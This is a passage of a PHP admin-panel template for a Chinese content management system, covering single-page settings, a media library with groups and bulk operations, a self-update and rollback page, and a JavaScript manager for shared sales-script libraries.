          <div class="card">
            <h3>发布设置</h3>
            <div class="field"><label class="f">所属站点（可不选；站点多时用搜索框查找）</label>
              <input type="text" class="dk-site-search" placeholder="输入站点名称 / 路径 / ID 搜索…" autocomplete="off" style="margin-bottom:6px">
              <select name="site_id">
                <option value="0" <?php echo empty($edit) ? 'selected' : ''; ?>>全部站点（只在主站存一份，全站共享显示）</option>
                <?php if (!empty($edit) && intval($edit['site_id']) > 0): $__cs = cms_site_by_id(intval($edit['site_id'])); if ($__cs): ?><option value="<?php echo intval($__cs['id']); ?>" selected><?php echo h($__cs['name']); ?> (#<?php echo intval($__cs['id']); ?>)</option><?php endif; endif; ?>
              </select></div>
            <div class="field"><label class="f">挂到栏目（可选，选「单页」类型栏目才会显示在顶部导航）</label><select name="category_id">
              <option value="0">— 不挂栏目（仅用 /p/路径名.html 访问）—</option>
              <?php foreach ($cats as $c): if ($c['type'] !== 'page') continue; ?><option value="<?php echo $c['id']; ?>" <?php echo (!empty($edit) && intval($edit['category_id'])===intval($c['id']))?'selected':''; ?>><?php echo h($c['name']); ?>（#<?php echo $c['id']; ?>）</option><?php endforeach; ?>
            </select></div>
            <div class="field"><label class="f">状态</label><select name="status">
              <option value="publish" <?php echo (empty($edit) || $edit['status']==='publish')?'selected':''; ?>>发布</option>
              <option value="draft" <?php echo (!empty($edit) && $edit['status']==='draft')?'selected':''; ?>>草稿</option>
            </select></div>
            <div class="field"><label class="f">SEO 描述</label>
              <textarea name="summary" rows="3"><?php echo h($edit['summary'] ?? ''); ?></textarea></div>
            <div class="field"><label class="f">关键词（逗号分隔）</label>
              <input type="text" name="keywords" value="<?php echo h(($edit && $edit['keywords']) ? implode(',', json_decode($edit['keywords'], true) ?: []) : ''); ?>"></div>
            <p class="muted">单页适合「关于我们 / 联系我们 / 服务承诺」等独立页面，不参与文章列表。要出现在顶部导航：先在「导航栏目」新建一个 <code>page（单页）</code> 类型栏目，再把本页挂到该栏目即可。</p>
          </div>
        </div>
      </div>
      <div class="ae-actions">
        <button class="btn btn-primary" name="save_article" value="1">保存单页</button>
        <a class="btn btn-line" href="admin.php?page=pages">返回列表</a>
      </div>
      </form>
      <script>
      function dkPageSlugAuto(){
        var t=document.getElementById('dkPageTitle'), s=document.getElementById('dkPageSlug');
        if(!t||!s) return;
        var v = (window.pinyinSlug ? window.pinyinSlug(t.value) : '').replace(/[^a-z0-9\-]/g,'');
        if(!v){ alert('无法生成拼音路径，请手动填写英文路径名（如 about）'); return; }
        s.value = v;
      }
      </script>
      <?php dk_editor_script(); ?>
    <?php endif; ?>

    <?php if ($page === 'materials-groups'): ?>
      <?php if (isset($_GET['ok'])): ?><div class="alert-ok">分组已保存。</div><?php endif; ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">素材库分组 <span class="muted" style="font-weight:500">（分组 <?php echo count($matGroups); ?> 个 · 素材 <?php echo array_sum($matCounts) ?: 0; ?> 张）</span></h3>
          <a class="btn btn-line btn-sm" href="admin.php?page=materials">查看全部素材</a></div>
        <div class="matg-bar">
          <?php foreach ($matGroups as $g): ?>
          <span class="matg-chip <?php echo intval($editMatG['id'] ?? 0) === intval($g['id']) ? 'on' : ''; ?>">
            <a href="admin.php?page=materials&g=<?php echo intval($g['id']); ?>" title="查看该分组素材"><?php echo h($g['name']); ?>（<?php echo intval($matCounts[intval($g['id'])] ?? 0); ?>）</a>
            <a class="matg-mini" href="admin.php?page=materials-groups&edit_g=<?php echo intval($g['id']); ?>#matgform" title="重命名">✎</a>
            <a class="matg-mini danger" href="admin.php?del_matg=<?php echo intval($g['id']); ?>&csrf=<?php echo csrf_token(); ?>" title="删除分组及其素材" onclick="return confirm('删除该分组及其全部素材？不可恢复')">✕</a>
          </span>
          <?php endforeach; ?>
          <?php if (!empty($matCounts[0])): ?><span class="matg-chip muted">未分组（<?php echo intval($matCounts[0]); ?>）</span><?php endif; ?>
          <?php if (empty($matGroups)): ?><span class="muted">还没有分组，先在下面新建一个吧</span><?php endif; ?>
        </div>
        <p class="muted" style="margin:0 0 10px">点分组名可查看该分组图片；点 ✎ 重命名、✕ 删除。</p>
        <form method="post" id="matgform" class="matg-form"><?php echo csrf_field(); ?>
          <input type="hidden" name="matg_id" value="<?php echo intval($editMatG['id'] ?? 0); ?>">
          <input type="text" name="matg_name" value="<?php echo h($editMatG['name'] ?? ''); ?>" placeholder="分组名称，如：产品图 / 案例图 / 素材图" style="max-width:320px">
          <button class="btn btn-primary btn-sm" name="save_matg" value="1"><?php echo !empty($editMatG) ? '保存分组名' : '＋ 新建分组'; ?></button>
          <?php if (!empty($editMatG)): ?><a class="btn btn-line btn-sm" href="admin.php?page=materials-groups">取消重命名</a><?php endif; ?>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'materials-add'): ?>
      <?php if (isset($_GET['up_ok']) || isset($_GET['up_fail'])): ?><div class="alert-ok">上传完成：成功 <?php echo intval($_GET['up_ok'] ?? 0); ?> 张<?php if (intval($_GET['up_fail'] ?? 0) > 0): ?>，失败 <?php echo intval($_GET['up_fail']); ?> 张<?php endif; ?>。<?php if ($matG > 0): ?> <a href="admin.php?page=materials&g=<?php echo $matG; ?>">查看该分组素材 →</a><?php endif; ?></div><?php endif; ?>
      <?php if (isset($_GET['url_ok'])): ?><div class="alert-ok">已添加素材 <?php echo intval($_GET['url_ok']); ?> 条<?php if (intval($_GET['url_skip'] ?? 0) > 0): ?>，跳过 <?php echo intval($_GET['url_skip']); ?> 条（无效或已存在）<?php endif; ?>。<?php if ($matG > 0): ?> <a href="admin.php?page=materials&g=<?php echo $matG; ?>">查看该分组素材 →</a><?php endif; ?></div><?php endif; ?>

      <div class="card">
        <div class="toolbar"><h3 style="margin:0">添加素材</h3>
          <a class="btn btn-line btn-sm" href="admin.php?page=materials-groups">分组管理</a></div>
        <?php
          $gSel = '<select name="group_id" style="max-width:280px"><option value="0"' . ($matG <= 0 ? ' selected' : '') . '>未分组</option>';
          foreach ($matGroups as $g) $gSel .= '<option value="' . intval($g['id']) . '"' . ($matG === intval($g['id']) ? ' selected' : '') . '>' . h($g['name']) . '</option>';
          $gSel .= '</select>';
        ?>
        <!-- v2026.09.22：单列纵排——共用「目标分组」置顶，两种添加方式各自成卡片，从上到下一步步来 -->
        <form method="post" enctype="multipart/form-data"><?php echo csrf_field(); ?>
          <div style="display:flex;align-items:center;gap:12px;flex-wrap:wrap;margin-bottom:16px">
            <label class="f" style="margin:0">目标分组<span class="muted" style="font-weight:400">（两种方式共用）</span></label>
            <?php echo $gSel; ?>
          </div>
          <div class="mat-up-card" style="margin-bottom:14px">
            <div style="font-weight:600;font-size:13.5px;margin-bottom:10px">方式一 · 上传本地图片 <span class="muted" style="font-weight:400;font-size:12px">（可多选，图片存到本站 /uploads/）</span></div>
            <div style="display:flex;gap:10px;align-items:center;flex-wrap:wrap">
              <input type="file" name="files[]" accept="image/*" multiple style="flex:1 1 320px;min-width:0">
              <button class="btn btn-primary" name="mat_upload" value="1">上传到素材库</button>
            </div>
          </div>
          <div class="mat-up-card">
            <div style="font-weight:600;font-size:13.5px;margin-bottom:10px">方式二 · 按链接添加 <span class="muted" style="font-weight:400;font-size:12px">（每行一个，可「名称,URL」，只登记图片链接不搬运文件）</span></div>
            <textarea class="mono" name="urls" rows="4" style="width:100%;box-sizing:border-box;display:block" placeholder="https://.../1.jpg&#10;产品主图,https://.../2.jpg"></textarea>
            <div style="margin-top:10px"><button class="btn btn-line" name="mat_add_url" value="1">按链接添加</button></div>
          </div>
        </form>
        <p class="hint">提示：目标分组不选则归入「未分组」；链接方式只保存图片地址（不重复搬运二进制），本地图片保存在本站 <code>/uploads/</code> 目录。</p>
      </div>
    <?php endif; ?>

    <?php if ($page === 'materials'): ?>
      <?php if (!empty($matStorage)): ?>
      <div class="card" style="margin-bottom:16px">
        <div style="display:flex;justify-content:space-between;align-items:center;font-size:13px;color:#475569;margin-bottom:6px">
          <b>素材库容量</b>
          <span><?php echo dk_mat_fmt_bytes($matStorage['used']); ?> / <?php echo dk_mat_fmt_bytes($matStorage['free'] === null ? $matStorage['used'] : ($matStorage['used'] + $matStorage['free'])); ?>（<?php echo intval($matStorage['count']); ?> 张<?php echo $matStorage['free'] === null ? ' · 剩余空间未知' : ''; ?>）</span>
        </div>
        <div style="height:8px;background:#e2e8f0;border-radius:6px;overflow:hidden">
          <?php
            $mqPct = ($matStorage['free'] === null) ? 0 : round($matStorage['used'] * 100 / ($matStorage['used'] + $matStorage['free']), 1);
            $mqTh = intval(cms_setting('mat_quota_threshold', '90'));
          ?>
          <div style="height:100%;width:<?php echo min(100, $mqPct); ?>%;background:<?php echo $mqPct >= $mqTh ? '#dc2626' : '#16a34a' ?>"></div>
        </div>
      </div>
      <?php endif; ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">素材列表 <span class="muted" style="font-weight:500">（<?php echo intval($matTotal ?? count($matRows)); ?> 张<?php echo $matG > 0 ? ' · ' . h($curMatGName) : ($matG === -1 ? ' · 未分组' : ''); ?>）</span></h3>
          <div style="display:flex;gap:8px;align-items:center;flex-wrap:wrap;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'materials', 'g' => $matG]); ?>
            <a class="btn btn-line<?php echo $matDupOnly ? ' active' : ''; ?>" href="admin.php?page=materials&g=<?php echo intval($matG); ?>&dup=1">重复外链（<?php echo $matDupExtraCount; ?>）</a>
            <?php if ($matDupExtraCount > 0): ?>
            <a class="btn btn-danger" href="admin.php?page=materials&g=<?php echo intval($matG); ?>&clean_dup_mat=1&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('将清理 <?php echo $matDupExtraCount; ?> 条重复外链记录，每组仅保留最新一条；外链只删数据库记录，本地上传图仍会按引用状态处理。')">清理重复外链</a>
            <?php endif; ?>
            <a class="btn btn-line" href="admin.php?page=materials-groups">分组管理</a>
            <a class="btn btn-primary" href="admin.php?page=materials-add<?php echo $matG > 0 ? '&g=' . $matG : ''; ?>">＋ 添加素材</a>
          </div>
        </div>
        <!-- 分组快速筛选：列表页仍显示分组，方便按分组快速浏览图片 -->
        <div class="matg-bar">
          <a class="matg-chip <?php echo $matG === 0 ? 'on' : ''; ?>" href="admin.php?page=materials">全部（<?php echo array_sum($matCounts) ?: 0; ?>）</a>
          <?php foreach ($matGroups as $g): ?>
          <a class="matg-chip <?php echo $matG === intval($g['id']) ? 'on' : ''; ?>" href="admin.php?page=materials&g=<?php echo intval($g['id']); ?>"><?php echo h($g['name']); ?>（<?php echo intval($matCounts[intval($g['id'])] ?? 0); ?>）</a>
          <?php endforeach; ?>
          <?php if (!empty($matCounts[0])): ?><a class="matg-chip <?php echo $matG === -1 ? 'on' : ''; ?>" href="admin.php?page=materials&g=-1">未分组（<?php echo intval($matCounts[0]); ?>）</a><?php endif; ?>
        </div>
        <?php if (isset($_GET['bulk_del'])): ?><div class="alert-ok">已删除 <?php echo intval($_GET['bulk_del']); ?> 张素材<?php if (isset($_GET['bulk_file'])): ?>，其中 <?php echo intval($_GET['bulk_file']); ?> 张已同时删除服务器图片文件<?php endif; ?><?php if (isset($_GET['bulk_kept']) && intval($_GET['bulk_kept']) > 0): ?>，<?php echo intval($_GET['bulk_kept']); ?> 张因仍被内容引用已保留文件<?php endif; ?>。</div><?php endif; ?>
        <?php if (isset($_GET['bulk_move'])): ?><div class="alert-ok">已把 <?php echo intval($_GET['bulk_move']); ?> 张素材移动到目标分组。</div><?php endif; ?>
        <?php if (isset($_GET['dup_clean'])): ?><div class="alert-ok">已清理 <?php echo intval($_GET['dup_clean']); ?> 条重复素材<?php if (intval($_GET['dup_file'] ?? 0) > 0): ?>，其中 <?php echo intval($_GET['dup_file']); ?> 张同时删除了服务器文件<?php endif; ?><?php if (intval($_GET['dup_kept'] ?? 0) > 0): ?>，<?php echo intval($_GET['dup_kept']); ?> 张因仍被引用保留了文件<?php endif; ?>。</div><?php endif; ?>
        <?php if (isset($_GET['bulk_none'])): ?><div class="err">请先勾选要操作的素材。</div><?php endif; ?>
        <?php if (isset($_GET['bulk_err'])): ?><div class="err">目标分组不存在。</div><?php endif; ?>
        <?php if (isset($_GET['mat_filedel'])): ?><div class="alert-ok">已删除该素材，并真实删除了服务器上的图片文件。</div><?php endif; ?>
        <?php if (isset($_GET['mat_kept'])): ?><div class="alert-warn">素材记录已删除，但该图片仍被文章/产品等内容引用，已保留服务器文件以免线上图片失效。</div><?php endif; ?>
        <?php if (empty($matRows)): ?>
          <p class="muted" style="text-align:center;padding:24px">该分组暂无素材</p>
        <?php else: ?>
        <!-- v2026.09.19：素材批量操作（批量删除 / 批量移动分组） -->
        <form method="post" id="matBulkForm" style="display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin:0 0 12px">
          <?php echo csrf_field(); ?>
          <input type="hidden" name="g" value="<?php echo intval($matG); ?>">
          <label style="display:flex;align-items:center;gap:6px;font-size:13px;color:#475569"><input type="checkbox" id="matSelAll" onchange="dkMatSelAll(this)"> 全选本页</label>
          <span class="muted" id="matSelInfo">已选 0 张</span>
          <select name="move_gid" style="width:auto">
            <option value="0">未分组</option>
            <?php foreach ($matGroups as $g): ?><option value="<?php echo intval($g['id']); ?>"><?php echo h($g['name']); ?></option><?php endforeach; ?>
          </select>
          <button class="btn btn-line btn-sm" name="mat_bulk" value="move" data-bulk="正在批量移动素材…" onclick="return dkMatBulkConfirm('move')">批量移动分组</button>
          <button class="btn btn-danger btn-sm" name="mat_bulk" value="del" data-bulk="正在批量删除素材…" onclick="return dkMatBulkConfirm('del')">批量删除</button>
        </form>
        <div class="mat-grid">
          <?php foreach ($matRows as $m):
            $mgid = intval($m['group_id']);
            $mgName = ($mgid > 0 && isset($matGroupNames[$mgid])) ? $matGroupNames[$mgid] : '';
            $mid = intval($m['id']);
            $dupRole = $matDupRoles[$mid] ?? '';
            $dupCount = $matDupCount[$mid] ?? 0;
            $dupBadge = $dupRole ? '<span class="mat-dup-badge ' . $dupRole . '">' . ($dupRole === 'keep' ? '保留×' : '重复×') . $dupCount . '</span>' : '';
          ?>
          <div class="mat-item<?php echo $dupRole === 'extra' ? ' mat-dup-extra' : ($dupRole === 'keep' ? ' mat-dup-keep' : ''); ?>">
            <label class="mat-pick" style="position:absolute;top:6px;left:6px;background:rgba(255,255,255,.9);border-radius:6px;padding:2px 5px;cursor:pointer;z-index:2">
              <input type="checkbox" form="matBulkForm" name="mids[]" value="<?php echo intval($m['id']); ?>" onchange="dkMatSelCount()" style="margin:0">
            </label>
            <div class="ph"><img src="<?php echo h($m['url']); ?>" alt="" loading="lazy" data-u="<?php echo h($m['url']); ?>" onclick="dkImgView(this.getAttribute('data-u'))" style="cursor:zoom-in"><?php echo $dupBadge; ?></div>
            <div class="nm" title="<?php echo h($m['name']); ?>"><?php echo h($m['name']); ?></div>
            <div class="mt"><?php echo $m['source'] === 'plugin' ? '插件同步' : '后台上传'; ?><?php echo $mgName !== '' ? ' · ' . h($mgName) : ' · 未分组'; ?></div>
            <div class="ops">
              <a href="javascript:;" data-u="<?php echo h($m['url']); ?>" onclick="dkImgView(this.getAttribute('data-u'))">查看</a>
              <a href="javascript:;" data-u="<?php echo h($m['url']); ?>" onclick="dkCopyMat(this.getAttribute('data-u'), this)">复制链接</a>
              <a href="admin.php?del_mat=<?php echo intval($m['id']); ?>&g=<?php echo $matG; ?>&csrf=<?php echo csrf_token(); ?>" style="color:#ef4444" onclick="return confirm('删除这张素材？\n将真实删除服务器上的图片文件（若仍被内容引用则保留文件）。')">删除</a>
            </div>
          </div>
          <?php endforeach; ?>
        </div>
        <?php if ($matPages > 1): ?><?php echo dk_pager($matPg, $matPages, $matTotal, $matOff, $matPer, 'mp', 'page=materials&g=' . $matG . ($matDupOnly ? '&dup=1' : ''), ['perKey' => 'mper', 'perOpts' => [30, 60, 120, 240], 'q' => $q, 'unit' => '张']); ?><?php endif; ?>
        <?php endif; ?>
      </div>
    <?php endif; ?>

    <?php if ($page === 'update'): ?>
      <?php
      // v1.9：自助升级页（内嵌后台，与话术库同为 page 分支，不跳出后台框架）
      $__curVer = cms_current_version();
      $__manifest = null; $__mErr = '';
      try { $__manifest = cms_upgrade_fetch_manifest(); } catch (Exception $__e) { $__mErr = $__e->getMessage(); }
      $__latest = $__manifest ? (string)$__manifest['latest'] : '';
      $__need = $__manifest ? version_compare($__curVer, $__latest, '<') : false;
      ?>
      <div class="card">
        <h3>检查更新</h3>
        <p class="muted" style="margin-top:-6px">从官网获取最新版本，自动下载校验并备份后覆盖。升级不会改动 config.php、install.lock、uploads/、自定义模板，数据库新字段由程序自动补齐。</p>
        <?php if ($dkUpMsg !== ''): ?>
          <div class="msg <?php echo $dkUpMsgType === 'ok' ? 'ok' : 'err'; ?>" style="padding:12px 15px;border-radius:8px;margin:12px 0;font-size:14px;line-height:1.7;<?php echo $dkUpMsgType === 'ok' ? 'background:#ecfdf5;color:#065f46' : 'background:#fef2f2;color:#991b1b'; ?>"><?php echo h($dkUpMsg); ?></div>
        <?php endif; ?>
        <div class="kv" style="display:flex;gap:14px;flex-wrap:wrap;margin:14px 0">
          <div style="background:#f8fafc;border:1px solid #e8edf5;border-radius:8px;padding:10px 16px;font-size:14px">当前版本：<b style="color:#2563eb">v<?php echo h($__curVer); ?></b></div>
          <?php if ($__manifest): ?>
            <div style="background:#f8fafc;border:1px solid #e8edf5;border-radius:8px;padding:10px 16px;font-size:14px">官网最新：<b style="color:#2563eb">v<?php echo h($__latest); ?></b></div>
            <?php if (!empty($__manifest['released'])): ?>
              <div style="background:#f8fafc;border:1px solid #e8edf5;border-radius:8px;padding:10px 16px;font-size:14px">发布日期：<b style="color:#2563eb"><?php echo h($__manifest['released']); ?></b></div>
            <?php endif; ?>
          <?php endif; ?>
        </div>
        <?php if ($__mErr !== ''): ?>
          <div class="msg err" style="padding:12px 15px;border-radius:8px;background:#fef2f2;color:#991b1b;font-size:14px;line-height:1.7">
            <b>无法连接官网获取版本清单：</b><?php echo h($__mErr); ?><br>
            请检查服务器能否访问外网后重试；或从官网手动下载安装包覆盖（保留 <code>config.php</code>）。
          </div>
        <?php else: ?>
          <?php if (!empty($__manifest['changelog'])): ?>
            <h4 style="margin:18px 0 10px;font-size:15px">更新说明</h4>
            <ul style="line-height:1.9;font-size:14px;padding-left:20px;margin:0">
              <?php foreach (array_slice((array)$__manifest['changelog'], 0, 8) as $__it):
                  $__v = is_array($__it) ? (isset($__it['version']) ? $__it['version'] : '') : '';
                  $__note = is_array($__it) ? (isset($__it['note']) ? $__it['note'] : '') : (string)$__it; ?>
                <li><?php if ($__v !== '') echo '<b>v' . h($__v) . '</b> '; echo h($__note); ?></li>
              <?php endforeach; ?>
            </ul>
          <?php endif; ?>
          <div style="margin-top:18px">
          <?php if ($__need): ?>
            <form method="post" action="admin.php?page=update" onsubmit="return confirm('确认升级到 v<?php echo h($__latest); ?>？升级前会自动备份，出问题可在本页回滚。');" style="display:inline">
              <?php echo csrf_field(); ?>
              <input type="hidden" name="up_step" value="do">
              <button class="btn btn-primary" type="submit">立即升级到 v<?php echo h($__latest); ?></button>
            </form>
          <?php else: ?>
            <span class="msg ok" style="display:inline-block;padding:10px 16px;border-radius:8px;background:#ecfdf5;color:#065f46;font-size:14px">已是最新版本，无需升级。</span>
          <?php endif; ?>
          </div>
        <?php endif; ?>
      </div>
      <?php $__backs = cms_upgrade_list_backups(); if ($__backs): ?>
      <div class="card">
        <h3>历史备份（可回滚）</h3>
        <p class="muted" style="margin-top:-6px">每次升级都会自动备份被覆盖的程序文件，若升级后异常可回滚到升级前。</p>
        <ul style="line-height:2;font-size:14px;padding-left:20px;margin:0">
          <?php foreach ($__backs as $__b): ?>
            <li>备份 <code><?php echo h($__b['ts']); ?></code>：v<?php echo h($__b['from']); ?> → v<?php echo h($__b['to']); ?>
              <form method="post" action="admin.php?page=update" style="display:inline" onsubmit="return confirm('确认回滚到此备份？当前程序文件将被备份中的旧版覆盖。');">
                <?php echo csrf_field(); ?>
                <input type="hidden" name="up_step" value="rollback">
                <input type="hidden" name="ts" value="<?php echo h($__b['ts']); ?>">
                <button class="btn btn-sm btn-danger" type="submit" style="padding:5px 12px;font-size:12px">回滚到此版本</button>
              </form>
            </li>
          <?php endforeach; ?>
        </ul>
      </div>
      <?php endif; ?>
    <?php endif; ?>

    <?php if ($page === 'talkhuashu'): ?>
      <?php
      // v5.37.95：话术库 = CMS 自带功能，内嵌管理页（左侧菜单 + 右侧库列表），与授权后台 UI 一致
      $__hsKey = '';
      try { $__row = $pdo->query("SELECT v FROM cms_settings WHERE k='hs_admin_key' LIMIT 1")->fetch(); if ($__row) $__hsKey = (string)$__row['v']; } catch (Throwable $__e) {}
      if ($__hsKey === '') {
          $__hsKey = bin2hex(random_bytes(16));
          try { $__st = $pdo->prepare("INSERT INTO cms_settings (k,v) VALUES ('hs_admin_key',?) ON DUPLICATE KEY UPDATE v=VALUES(v)"); $__st->execute([$__hsKey]); } catch (Throwable $__e2) {}
      }
      ?>
      <script>window.HS_ADMIN_KEY = <?php echo json_encode($__hsKey); ?>;</script>
      <div id="hs-sec-container"></div>
      <script>
function toast(msg){
    var t=document.getElementById('hs-toast');
    if(!t){t=document.createElement('div');t.id='hs-toast';t.style.cssText='position:fixed;left:50%;bottom:30px;transform:translateX(-50%);background:#1e293b;color:#fff;padding:10px 20px;border-radius:9px;font-size:13px;z-index:100000;opacity:0;transition:opacity .2s;pointer-events:none';document.body.appendChild(t);}
    t.textContent=msg;t.style.opacity='1';clearTimeout(t._timer);t._timer=setTimeout(function(){t.style.opacity='0'},1600);
}
// ========== 话术库管理（数据走 huashu.php 管理端接口，k=后台密钥） ==========
function hsBase(){return 'huashu.php?k='+encodeURIComponent(window.HS_ADMIN_KEY||'');}
function hesc(s){return String(s==null?'':s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#39;');}
function hsApi(a,data){
    return fetch(hsBase()+'&a='+encodeURIComponent(a),{method:'POST',credentials:'same-origin',headers:{'Content-Type':'application/json'},body:JSON.stringify(data||{})}).then(function(r){return r.json();});
}
function hsBadge(t){var m={text:['话术库','#eff6ff','#2563eb'],image:['图片库','#fef3c7','#b45309'],video:['视频库','#fce7f3','#be185d']};var x=m[t]||m.text;return '<span style="display:inline-block;padding:1px 8px;border-radius:999px;font-size:11px;font-weight:700;background:'+x[1]+';color:'+x[2]+'">'+x[0]+'</span>';}
function hsCopyText(t){
    function ok(){toast('已复制');}
    function fb(){var ta=document.createElement('textarea');ta.value=t;ta.style.cssText='position:fixed;left:-9999px';document.body.appendChild(ta);ta.select();try{document.execCommand('copy');ok();}catch(e){}document.body.removeChild(ta);}
    if(navigator.clipboard&&window.isSecureContext){navigator.clipboard.writeText(t).then(ok,fb);}else{fb();}
}
function hsModal(title,bodyHtml,onOk){
    var m=document.createElement('div');
    m.style.cssText='position:fixed;inset:0;background:rgba(15,23,42,.45);z-index:99999;display:flex;align-items:center;justify-content:center';
    m.innerHTML='<div style="background:#fff;border-radius:14px;width:92%;max-width:420px;padding:18px;box-shadow:0 10px 40px rgba(0,0,0,.22)">'+
        '<h3 style="margin:0 0 12px;font-size:16px">'+title+'</h3>'+bodyHtml+
        '<div style="display:flex;gap:10px;margin-top:14px">'+
        '<button style="flex:1;padding:10px;border-radius:9px;border:none;background:#f3f4f6;cursor:pointer" id="hs-m-c">取消</button>'+
        '<button style="flex:1;padding:10px;border-radius:9px;border:none;background:#2563eb;color:#fff;font-weight:700;cursor:pointer" id="hs-m-s">保存</button></div></div>';
    document.body.appendChild(m);
    m.querySelector('#hs-m-c').onclick=function(){document.body.removeChild(m);};
    m.querySelector('#hs-m-s').onclick=function(){if(onOk(m)===false)return;document.body.removeChild(m);};
}
function hsTypeSel(cur){
    return '<select id="hs-m-type" style="width:100%;padding:9px 10px;border:1.5px solid #e5e7eb;border-radius:9px;font-size:14px;box-sizing:border-box">'+
        '<option value="text"'+(cur==='text'?' selected':'')+'>话术库</option>'+
        '<option value="image"'+(cur==='image'?' selected':'')+'>图片库</option>'+
        '<option value="video"'+(cur==='video'?' selected':'')+'>视频库</option></select>';
}
function hsCreate(){
    hsModal('新建话术库',
        '<div style="margin-bottom:10px"><label style="display:block;font-size:12px;color:#6b7280;margin-bottom:4px">名称</label><input id="hs-m-name" maxlength="30" placeholder="如：销售部话术库" style="width:100%;padding:9px 10px;border:1.5px solid #e5e7eb;border-radius:9px;font-size:14px;box-sizing:border-box"></div>'+
        '<div><label style="display:block;font-size:12px;color:#6b7280;margin-bottom:4px">类型</label>'+hsTypeSel('text')+'</div>',
        function(m){
            var name=m.querySelector('#hs-m-name').value.trim();
            if(!name){toast('请填写名称');return false;}
            hsApi('lib_save',{name:name,type:m.querySelector('#hs-m-type').value}).then(function(d){if(d&&d.ok){toast('已创建');hsLoad();}});
        });
}
function hsEdit(id,name,type){
    hsModal('编辑话术库',
        '<div style="margin-bottom:10px"><label style="display:block;font-size:12px;color:#6b7280;margin-bottom:4px">名称</label><input id="hs-m-name" maxlength="30" value="'+hesc(name)+'" style="width:100%;padding:9px 10px;border:1.5px solid #e5e7eb;border-radius:9px;font-size:14px;box-sizing:border-box"></div>'+
        '<div><label style="display:block;font-size:12px;color:#6b7280;margin-bottom:4px">类型</label>'+hsTypeSel(type)+'</div>',
        function(m){
            var nm=m.querySelector('#hs-m-name').value.trim();
            if(!nm){toast('请填写名称');return false;}
            hsApi('lib_save',{id:id,name:nm,type:m.querySelector('#hs-m-type').value}).then(function(d){if(d&&d.ok){toast('已保存');hsLoad();}});
        });
}
function renderHuashu(){
    var c=document.getElementById('hs-sec-container');
    if(!c)return;
    c.innerHTML='<div style="background:#fff;border:1px solid #e5e7eb;border-radius:12px;padding:14px 16px;margin-bottom:12px;display:flex;align-items:center;gap:10px;flex-wrap:wrap">'+
        '<span style="font-size:16px;font-weight:800">💬 话术库</span>'+
        '<span style="font-size:12px;color:#9ca3af">每个话术库都有免登录独立链接，可配置到企微应用 / 侧边栏，或直接发给团队。点「打开」进入库内录入与管理内容。</span>'+
        '<button class="btn" style="margin-left:auto" onclick="hsCreate()">＋ 新建话术库</button>'+
    '</div><div id="hs-lib-list"><div style="color:#9ca3af;font-size:13px;padding:10px 2px">加载中…</div></div>';
    hsLoad();
}
function hsLoad(){
    var box=document.getElementById('hs-lib-list');
    if(!box)return;
    fetch(hsBase()+'&a=libs',{credentials:'same-origin'}).then(function(r){return r.json();}).then(function(d){
        if(!d||!d.ok){box.innerHTML='<div style="color:#dc2626;font-size:13px;padding:10px 2px">加载失败：'+hesc((d&&d.error)||'网络错误')+'</div>';return;}
        var libs=d.libs||[];
        if(!libs.length){box.innerHTML='<div style="color:#9ca3af;font-size:13px;padding:24px 2px">还没有话术库，点右上角「＋ 新建话术库」创建第一个。</div>';return;}
        box.innerHTML=libs.map(function(l){
            return '<div class="hs-lib-card" data-id="'+l.id+'" data-name="'+hesc(l.name)+'" data-type="'+hesc(l.type)+'" data-url="'+hesc(l.url)+'" style="background:#fff;border:1px solid #e5e7eb;border-radius:12px;padding:13px 15px;margin-bottom:10px">'+
                '<div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap">'+
                    '<b style="font-size:15px">'+hesc(l.name)+'</b>'+hsBadge(l.type)+
                    (+l.enabled===0?'<span style="display:inline-block;padding:1px 8px;border-radius:999px;font-size:11px;font-weight:700;background:#f3f4f6;color:#9ca3af">已停用</span>':'')+
                    '<span style="font-size:12px;color:#9ca3af">'+(l.groups||0)+' 分组 · '+(l.items||0)+' 条内容</span>'+
                    '<a href="'+hesc(l.url)+'" target="_blank" rel="noopener" style="margin-left:auto;text-decoration:none"><button class="btn">打开</button></a>'+
                '</div>'+
                '<div style="display:flex;align-items:center;gap:8px;background:#f9fafb;border:1px solid #e5e7eb;border-radius:9px;padding:6px 10px;margin-top:8px">'+
                    '<span style="flex:1;font-size:12px;color:#6b7280;word-break:break-all">'+hesc(l.url)+'</span>'+
                    '<button class="btn gray" data-op="copy">复制链接</button>'+
                '</div>'+
                '<div style="display:flex;gap:7px;flex-wrap:wrap;margin-top:9px">'+
                    '<button class="btn gray" data-op="edit">✏️ 改名 / 类型</button>'+
                    '<button class="btn gray" data-op="token">🔄 重置链接</button>'+
                    '<button class="btn gray" data-op="toggle">'+(+l.enabled===0?'✅ 启用':'⏸ 停用')+'</button>'+
                    '<button class="btn gray" data-op="dup">📋 复制库</button>'+
                    '<button class="btn" style="background:#fee2e2;color:#dc2626" data-op="del">🗑 删除</button>'+
                '</div>'+
            '</div>';
        }).join('');
        box.onclick=function(ev){
            var b=ev.target.closest?ev.target.closest('[data-op]'):null;
            if(!b)return;
            var card=b.closest('.hs-lib-card');if(!card)return;
            var id=+card.getAttribute('data-id'),name=card.getAttribute('data-name'),type=card.getAttribute('data-type'),url=card.getAttribute('data-url');
            var op=b.getAttribute('data-op');
            if(op==='copy'){hsCopyText(url);}
            else if(op==='edit'){hsEdit(id,name,type);}
            else if(op==='token'){if(confirm('重置后旧链接立即失效，需要把新链接重新配置到企微侧边栏。确定重置「'+name+'」的链接？'))hsApi('lib_token',{id:id}).then(function(d){if(d&&d.ok){toast('已重置');hsLoad();}});}
            else if(op==='toggle'){hsApi('lib_toggle',{id:id}).then(function(){hsLoad();});}
            else if(op==='dup'){toast('正在复制…');hsApi('lib_copy',{id:id}).then(function(d){if(d&&d.ok){toast('已创建副本（含全部分组和话术）');hsLoad();}else{toast((d&&d.msg)||'复制失败');}});}
            else if(op==='del'){if(confirm('删除「'+name+'」及其全部分组和内容，不可恢复。确定？'))hsApi('lib_del',{id:id}).then(function(d){if(d&&d.ok){toast('已删除');hsLoad();}});}
        };
